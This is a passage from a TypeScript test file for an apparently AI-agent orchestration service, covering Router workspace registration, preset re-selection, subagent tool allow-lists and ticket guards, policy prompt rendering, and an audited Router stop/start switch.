      const stale = await api('GET', 'dsh-sessions')
      expect(stale.status).toBe(200)
      expect((stale.body as { items: { sessionId: string }[] }).items.map(row => row.sessionId)).toEqual(['session-listed'])
    } finally { vi.useRealTimers() }
  })
})

describe('the Router conversation keeps its own Workspace', () => {
  /**
   * The Router talks about the deployment rather than working inside its checkout, so its conversation must not be
   * accounted to the project's Workspace — which is where `process.cwd()` put it, and why the client had to hide its row
   * among the project's own conversations. A Workspace accounts only for a Session whose stored `cwd` equals its `path`,
   * so the Router gets a directory of its own and that directory is registered.
   */
  it('registers a Router Workspace beside the state directory and reports it as the Router home', async () => {
    const created: string[] = []
    // `services` is a plain record in this harness, so the previous registry is read back as one rather than spread.
    const previous = services.workspaceRegistry as Record<string, unknown>
    services.workspaceRegistry = {
      ...previous,
      list: () => [] as never[],
      create: async (cwd: string) => {
        created.push(cwd)
        const entity = { id: cwd, title: cwd, sessionIds: [] as string[], detachSession: async () => {},
          attachSession: async (sessionId: string) => { entity.sessionIds.push(sessionId) } }
        return { id: cwd }
      },
    } as unknown as typeof services.workspaceRegistry
    const fresh = await restart()
    await fresh.ready
    const wanted = join(directory, 'router-workspace')
    // Registered exactly where its conversations will live, beside the state directory and outside the checkout.
    expect(created).toContain(wanted)
    expect(existsSync(wanted)).toBe(true)
    // The same directory is what the route hands the client, so a row's `cwd` can be recognised as already at home.
    expect(fresh.sessions.routerDirectory().replaceAll('\\', '/').toLowerCase()).toBe(wanted.replaceAll('\\', '/').toLowerCase())
  })

  it('reuses a Router Workspace the host already has instead of registering a second one', async () => {
    const wanted = join(directory, 'router-workspace')
    const create = vi.fn(async (cwd: string) => ({ id: cwd }))
    // The registry spells a stored path its own way; only the meaning has to match, so a trailing separator may not
    // make this look like a different directory. Case is varied only on Windows, where the filesystem folds it: on
    // POSIX two different spellings of case *are* two different directories, and asserting otherwise would be wrong.
    const spelling = process.platform === 'win32' ? wanted.toUpperCase() + '\\' : wanted + '/'
    services.workspaceRegistry = {
      ...(services.workspaceRegistry as Record<string, unknown>),
      list: () => [{ id: 'existing', path: spelling }] as never[],
      create,
    } as unknown as typeof services.workspaceRegistry
    const fresh = await restart()
    await fresh.ready
    expect(create).not.toHaveBeenCalled()
  })
})

it('selects its own preset again for a main Session or worker a person switched before its first turn, and not after it', async () => {
  const { sessionId } = await acceptedTicket()
  // DSH's preset registry, which takes a selection only before a Session's first turn.
  const started = new Set<string>()
  const presets = { select: vi.fn(async (agent: { id: string }, preset: string) => {
    if (started.has(agent.id)) throw Object.assign(new Error('This session has already started'), { code: 'agent-preset/locked' })
    return preset
  }) }
  services.agentPresets = presets
  await (await restart()).ready
  const emit = (sessionId: string, preset: string) => (runtime as unknown as { ctx: Context }).ctx.emit('agent-preset/selected', sessionId, preset)
  // A person opened the blank main Session in DSH's Web UI, which selected the default preset for it.
  emit(runtime.masterId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(runtime.masterId), 'dsh-superagent-router'))
  // Its own preset, which that selection announces the same way, is left alone.
  presets.select.mockClear()
  emit(runtime.masterId, 'dsh-superagent-router'); await Promise.resolve()
  expect(presets.select).not.toHaveBeenCalled()
  emit(sessionId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(sessionId), 'dsh-superagent-worker'))
  // A conversation a person opened by choosing Router in the picker is corrected the same way. Live, DSH stamped the
  // profile default over that choice, and the Session ran with read/skill/read_image only — a Router with no dispatcher.
  const manualId = 'session-manual-router-picked'
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId: manualId, agentPreset: 'dsh-superagent-router' })
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: agents.get(manualId)! } as never)
  presets.select.mockClear()
  emit(manualId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(manualId), 'dsh-superagent-router'))  // Another Session is not one of dsh-superagent's.
  presets.select.mockClear()
  emit('someone-else', 'standard'); emit('worker-nothing', 'standard'); await Promise.resolve()
  expect(presets.select).not.toHaveBeenCalled()
  // After its first turn the registry refuses any selection, which changes nothing and is not an error.
  started.add(runtime.masterId)
  emit(runtime.masterId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledTimes(1))
  await expect(presets.select.mock.results[0]!.value).rejects.toMatchObject({ code: 'agent-preset/locked' })
})

it('drops the Router surface when the same Session is re-composed under another preset', async () => {
  // DSH re-composes a Session in place, reusing its `agent.ctx`. A binding left from the Router composition would keep its
  // restricted allow-list and its delegation guards on a Session that is no longer a Router — a standard conversation that
  // cannot run its own shell. The composition follows the preset each time.
  const sessionId = 'session-switch-away'
  // The handler reaches `child.get('agentPresets')` only when it has to ask for a re-selection; this test is about the
  // composition, so the registry only needs to exist and answer the selection itself.
  services.agentPresets = { select: vi.fn(async (_agent: unknown, preset: string) => preset) }
  await (await restart()).ready
  await (controller.create as (request: { sessionId: string; agentPreset: string }) => Promise<void>)({ sessionId, agentPreset: 'dsh-superagent-router' })
  const agent = agents.get(sessionId)!
  const emit = (preset: string) => (runtime as unknown as { ctx: Context }).ctx.emit('agent-preset/selected', sessionId, preset)
  emit('dsh-superagent-router')
  await vi.waitFor(() => expect(guards.get(sessionId)).toBeTypeOf('function'))
  expect(guards.get(sessionId)!({ name: 'subagent', arguments: {} })).toMatch(/^This Router dispatches work/)
  // The person switches it to the ordinary preset: the Router guards and allow-list must not survive that.
  emit('standard')
  await vi.waitFor(() => expect(guards.get(sessionId)).toBeUndefined())
})

it('gives a subagent of a worker only the worker\'s work tools, and none once the ticket ended', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  // DSH creates the subagent under the standard preset, with the worker's Session as its parent.
  await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-1' })
  const child = agents.get('child-1')! as unknown as { session: { header: { parentSession?: string } } }
  child.session.header = { parentSession: sessionId }
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: child } as never)
  expect(restricts.get('child-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
  expect(guards.get('child-1')!()).toBeUndefined()
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get('child-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
  // Another Session's subagent is left as it is.
  await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-2' })
  const other = agents.get('child-2')! as unknown as { session: { header: { parentSession?: string } } }
  other.session.header = { parentSession: 'someone-else' }
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: other } as never)
  expect(restricts.get('child-2')).toBeUndefined()
})

it('gives a subagent of a worker\'s subagent the same work tools and guard', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  const create = controller.create as (options: { sessionId: string }) => Promise<void>
  const created = (runtime as unknown as { ctx: Context }).ctx
  for (const [id, parent] of [['child-1', sessionId], ['grandchild-1', 'child-1']] as const) {
    await create({ sessionId: id })
    const agent = agents.get(id)! as unknown as { session: { header: { parentSession?: string } } }
    agent.session.header = { parentSession: parent }
    await created.parallel('agent/created', { agent } as never)
  }
  expect(restricts.get('grandchild-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get('grandchild-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
})

it('gives the Assignment a restart starts the messages the replaced one had delivered but no step took, once', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  // A follow-up reaches the worker mid-turn, and the process stops before a step took it: DSH disposes the worker's agent
  // with its inbox.
  await receive(feishu('2', '另外改一下按钮', { root_id: 'om_1' }))
  const sent = () => deliveries.mock.calls.filter(([call]) => call.sessionId === sessionId && call.text.includes('另外改一下按钮')).length
  expect(sent()).toBe(1)
  const inbox = (agents.get(sessionId)! as unknown as { inbox: { nextTurn: unknown[]; nextStep: unknown[] } }).inbox
  inbox.nextTurn.length = 0; inbox.nextStep.length = 0
  const next = await restart()
  await next.ready; await next.idle()
  expect(next.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['ended', 'running'])
  expect(sent()).toBe(2)
})

it('ends the main Session\'s prompt with its Policy section, each rule on one line, and says orchestrator_eval holds no rules', async () => {
  const settings = runtime.store.settings()
  const rules = settings.policy.rules.map(rule => rule.id === 'copy'
    ? { ...rule, name: 'Copy\nfixes', instruction: 'Fix typos.\n- Keep the tone.\n\n## Not a heading' } : rule)
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const prompt = (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = prompt.slice(prompt.indexOf('## Policy'))
  // Nothing follows the section, whose lines after its head are exactly the enabled rules.
  expect(policy.trimEnd().split('\n').slice(2)).toEqual(runtime.store.settings().policy.rules.filter(rule => rule.enabled)
    .map(rule => rule.id === 'copy' ? '- Copy fixes (copy): Fix typos. - Keep the tone. ## Not a heading' : `- ${rule.name} (${rule.id}): ${rule.instruction}`))
  expect(prompt.indexOf('## Policy')).toBeGreaterThan(prompt.indexOf('Execution environment'))
  expect((tools.get(runtime.masterId)!.get('orchestrator_eval') as unknown as { description: string }).description).not.toMatch(/rules/)
})

it('keeps the Policy the main Session judges by in its prompt, after admission and the rest, as the latest save left it', async () => {
  const prompt = () => (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = () => { const text = prompt(), at = text.indexOf('## Policy'); return text.slice(at, text.indexOf('\n\n', at)) }
  const settings = runtime.store.settings()
  const line = (rule: { id: string; name: string; instruction: string }) => `- ${rule.name} (${rule.id}): ${rule.instruction}`
  expect(prompt().indexOf('## Policy')).toBeGreaterThan(prompt().indexOf('Assess proactive candidates yourself'))
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(settings.policy.rules.filter(rule => rule.enabled).map(line))
  expect(policy()).toContain(`Policy version ${policyVersion(settings)}; accept mode ${settings.eval.mode}.`)
  // The rules govern proactive candidates only; read beside an explicit request, they must not be taken to refuse it.
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only: an explicit request is routed as dispatch says, in any mode and whatever the rules.')
  // A save changes it from the next request: one rule disabled, the other's instruction changed.
  const rules = settings.policy.rules.map(rule => rule.id === 'copy' ? { ...rule, instruction: `${rule.instruction} Keep it short.` } : { ...rule, enabled: false })
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const saved = runtime.store.settings()
  expect(policy()).toContain(`Policy version ${policyVersion(saved)}`)
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(rules.filter(rule => rule.enabled).map(line))
  // With no rule enabled, a proactive candidate can only be ignored.
  await runtime.settings.save('policy', { ...saved.policy, rules: rules.map(rule => ({ ...rule, enabled: false })) }, runtime.store.blockRevision('policy'), 'panel')
  expect(policy()).toContain('No rule is enabled: a proactive candidate can only be ignored.')
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only')
})

it('stops the Router without stopping tickets, holding its mail in the durable queue until it starts again', async () => {
  // One running ticket first: stopping the Router must leave its worker alone.
  const { sessionId } = await acceptedTicket()
  deliveries.mockClear()
  // The switch is its own state, and the Executor gate is untouched.
  expect((await api('POST', 'router/stop', { reason: 'deploy window' })).body).toMatchObject({ paused: true, reason: 'deploy window' })
  expect(runtime.store.settings().paused).toBe(false)
  expect((await api('GET', 'state')).body).toMatchObject({ paused: false, router: { paused: true, reason: 'deploy window' } })
  // A message for the Router is accepted and held, and the Router's conversation is not woken by it.
  expect((await api('POST', 'router-chat', { text: 'hello while stopped' })).body).toMatchObject({ sent: true, queued: true, status: 'paused', requestId: expect.any(String), messageId: expect.any(String) })
  await runtime.idle()
  const held = relays(runtime.masterId).filter(item => item.text === 'hello while stopped')
  expect(held).toEqual([])
  // The worker keeps receiving work: a person's follow-up on the ticket's thread still reaches it.
  const followup = feishu('77', '˳�㿴�����', { mentions: [], root_id: 'om_1', sender_id: 'ou_guest' })
  await receive(followup)
  expect(relays(sessionId).map(item => item.text)).toEqual(['˳�㿴�����'])
  // Starting hands the held message over, and the state says so. The relay effect is ordered and durable, so the pass
  // that runs on start is what delivers it.
  expect((await api('POST', 'router/start')).body).toMatchObject({ paused: false })
  await runtime.idle()
  expect(relays(runtime.masterId).filter(item => item.text === 'hello while stopped')).toHaveLength(1)
  // Both transitions are audited, and a second stop/start of the same kind is refused.
  expect((await api('POST', 'router/start')).status).toBe(409)
  expect((await api('POST', 'router/stop', { reason: '' })).status).toBe(200)
  expect((await api('POST', 'router/stop', { reason: '' })).status).toBe(409)
  expect(auditTrail(runtime.store).map(entry => entry.action)).toEqual(['router.stop', 'router.start', 'router.stop'])
})

it('deletes a worker conversation through the API and by tool, and refuses the Router conversation itself', async () => {
  const { sessionId } = await acceptedTicket()
  // A deletion is confirmed twice: once by `confirm`, once by the tool's own literal.
  expect((await api('DELETE', `sessions/${sessionId}`)).status).toBe(400)
  const deleted = await api('DELETE', `sessions/${sessionId}?confirm=true`)
  expect(deleted.body).toMatchObject({ sessionId, kind: 'worker', archived: true })
  // The Router conversation cannot delete itself, through either surface.
  expect((await api('DELETE', `sessions/${runtime.masterId}?confirm=true`)).body)
    .toMatchObject({ code: 'routerSession' })
  expect(await runTool(runtime.masterId, 'orchestrator_session_delete', { session: runtime.masterId, confirm: true }))
    .toMatchObject({ code: 'routerSession', refused: expect.stringContaining('cannot delete itself') })
  expect(auditTrail(runtime.store).map(entry => [entry.action, entry.ok])).toEqual([['session.delete', true], ['session.delete', false],
    ['session.delete', false]])
})

it('offers the Router switch to the model as tools, which refuse a no-op instead of failing the turn', async () => {
  expect(await runTool(runtime.masterId, 'orchestrator_router_stop', { reason: 'operator asked' }))
    .toMatchObject({ router: { paused: true, reason: 'operator asked' } })
  // An already stopped Router is answered as a refusal carrying the current state, not as a thrown error.
  expect(await runTool(runtime.masterId, 'orchestrator_router_stop', { reason: 'again' }))
    .toMatchObject({ code: 'alreadyStopped', router: { paused: true, reason: 'operator asked' } })
  expect(await runTool(runtime.masterId, 'orchestrator_router_start', {}))
    .toMatchObject({ router: { paused: false } })
  expect(await runTool(runtime.masterId, 'orchestrator_router_start', {})).toMatchObject({ code: 'alreadyRunning' })
  // Both surfaced writes carry the tool origin, which is what tells them apart from a panel click.
  expect(auditTrail(runtime.store).map(entry => [entry.action, entry.by])).toEqual([['router.stop', 'tool'], ['router.start', 'tool']])
})
